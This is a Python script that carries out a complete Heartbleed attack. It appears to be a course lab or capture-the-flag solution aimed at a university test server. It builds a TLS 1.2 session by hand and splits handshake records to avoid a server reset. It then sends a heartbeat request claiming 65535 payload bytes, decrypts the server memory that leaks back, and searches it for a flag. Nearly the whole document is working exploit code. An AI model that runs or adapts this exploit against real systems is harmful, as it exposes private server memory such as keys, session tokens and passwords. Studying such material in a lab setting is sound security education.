#!/usr/bin/env python3
# Minimal Heartbleed over an established TLS 1.2 session (RSA + AES256-GCM-SHA384).
import hashlib, hmac, os, re, socket, struct, sys
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric.padding import PKCS1v15
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicKey
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST, PORT = 'cns-test.idlab.uantwerpen.be', 50021
V = b'\x03\x03'  # TLS 1.2 version bytes

# Record content types
CCS, HANDSHAKE, HEARTBEAT = 20, 22, 24


def prf(secret: bytes, label: bytes, seed: bytes, n: int) -> bytes:
    """TLS 1.2 PRF (P_SHA384, the hash of this cipher suite): expand secret into n bytes."""
    seed, a, out = label + seed, label + seed, b''
    while len(out) < n:
        a = hmac.new(secret, a, hashlib.sha384).digest()
        out += hmac.new(secret, a + seed, hashlib.sha384).digest()
    return out[:n]


def recvn(n: int) -> bytes:
    """Read exactly n bytes from the socket."""
    b = b''
    while len(b) < n:
        b += s.recv(n - len(b)) or sys.exit('closed')
    return b


def recv() -> tuple[int, bytes]:
    """Read one TLS record: 5-byte header (type, version, length), then the body."""
    t, _, n = struct.unpack('>BHH', recvn(5))
    return t, recvn(n)


def send(t: int, d: bytes) -> None:
    """Send one plaintext TLS record."""
    s.sendall(bytes([t]) + V + struct.pack('>H', len(d)) + d)


s = socket.create_connection((HOST, PORT))
hs = b''  # handshake transcript, hashed into the Finished message


def send_hs(t: int, body: bytes) -> None:
    """Send a handshake message split into 1-byte records.

    Unsplit, the server resets on any heartbeat reply >= 128 bytes. Why splitting
    gets past that is unknown (1-2 byte records work, 4 or more don't).
    """
    global hs
    msg = bytes([t]) + len(body).to_bytes(3, 'big') + body  # type + 3-byte length
    hs += msg
    for c in msg:
        send(HANDSHAKE, bytes([c]))


# --- ClientHello (type 1) ---
# version, client random, empty session id, one cipher suite (0x009d =
# TLS_RSA_WITH_AES_256_GCM_SHA384), null compression, heartbeat extension
# (0x000f, mode 1 = peer allowed to send).
cr = os.urandom(32)
ext = b'\x00\x0f\x00\x01\x01'
send_hs(1, V + cr + b'\x00' + b'\x00\x02\x00\x9d' + b'\x01\x00' + struct.pack('>H', len(ext)) + ext)

# --- ServerHello, Certificate, ServerHelloDone ---
# Collect the handshake bytes until ServerHelloDone (type 0x0e, empty body).
buf = b''
while not buf.endswith(b'\x0e\x00\x00\x00'):
    buf += recv()[1]
hs += buf
sr = buf[6:38]  # server random: after the 4-byte header and 2-byte version
# The Certificate message (0x0b) follows the ServerHello. Its layout is
# type(1) len(3) chain_len(3) cert_len(3) cert..., and the first cert is the server's.
certs = buf[buf.index(b'\x0b', 4 + int.from_bytes(buf[1:4], 'big')):]
cert = x509.load_der_x509_certificate(certs[10:10 + int.from_bytes(certs[7:10], 'big')])
pub = cert.public_key()
assert isinstance(pub, RSAPublicKey)

# --- ClientKeyExchange (type 16): pre-master secret, RSA-encrypted to the server ---
pms = V + os.urandom(46)
enc = pub.encrypt(pms, PKCS1v15())
send_hs(16, struct.pack('>H', len(enc)) + enc)

# Key schedule. For AES-GCM the key block is client key, server key, then 4-byte
# implicit IVs (salts); there are no MAC keys.
ms = prf(pms, b'master secret', cr + sr, 48)
kb = prf(ms, b'key expansion', sr + cr, 72)
ck, sk, civ, siv = kb[:32], kb[32:64], kb[64:68], kb[68:72]

seq = 0  # client write sequence number


def send_enc(t: int, d: bytes) -> None:
    """Send an AES-GCM record: nonce = implicit IV + 8-byte explicit part (the
    sequence number, sent in the clear); additional data = seq + type + version + length."""
    global seq
    n = struct.pack('>Q', seq)
    send(t, n + AESGCM(ck).encrypt(civ + n, d, n + bytes([t]) + V + struct.pack('>H', len(d))))
    seq += 1


# --- ChangeCipherSpec + Finished (type 0x14, 12 bytes of verify data) ---
send(CCS, b'\x01')
send_enc(HANDSHAKE, b'\x14\x00\x00\x0c' + prf(ms, b'client finished', hashlib.sha384(hs).digest(), 12))
while recv()[0] != HANDSHAKE:  # skip the server's CCS; its Finished follows (not verified)
    pass

# --- The bug: a heartbeat request (type 1) claiming 0xffff payload bytes but sending none.
# The server copies 0xffff bytes from its memory into the reply.
send_enc(HEARTBEAT, b'\x01\xff\xff')
rseq, leak = 1, b''  # server sequence 0 was its Finished
# Reply = type(1) + length(2) + payload(0xffff) + padding(16), split over several records
while len(leak) < 3 + 0xffff + 16:
    t, d = recv()
    # d = explicit nonce(8) + ciphertext + tag(16); the additional data holds the plaintext length
    aad = struct.pack('>QB', rseq, t) + V + struct.pack('>H', len(d) - 24)
    leak += AESGCM(sk).decrypt(siv + d[:8], d[8:], aad)
    rseq += 1

open('dump.bin', 'wb').write(leak)
print(set(re.findall(rb'cns\{[^}]*\}', leak)) or 'no flag, see dump.bin')
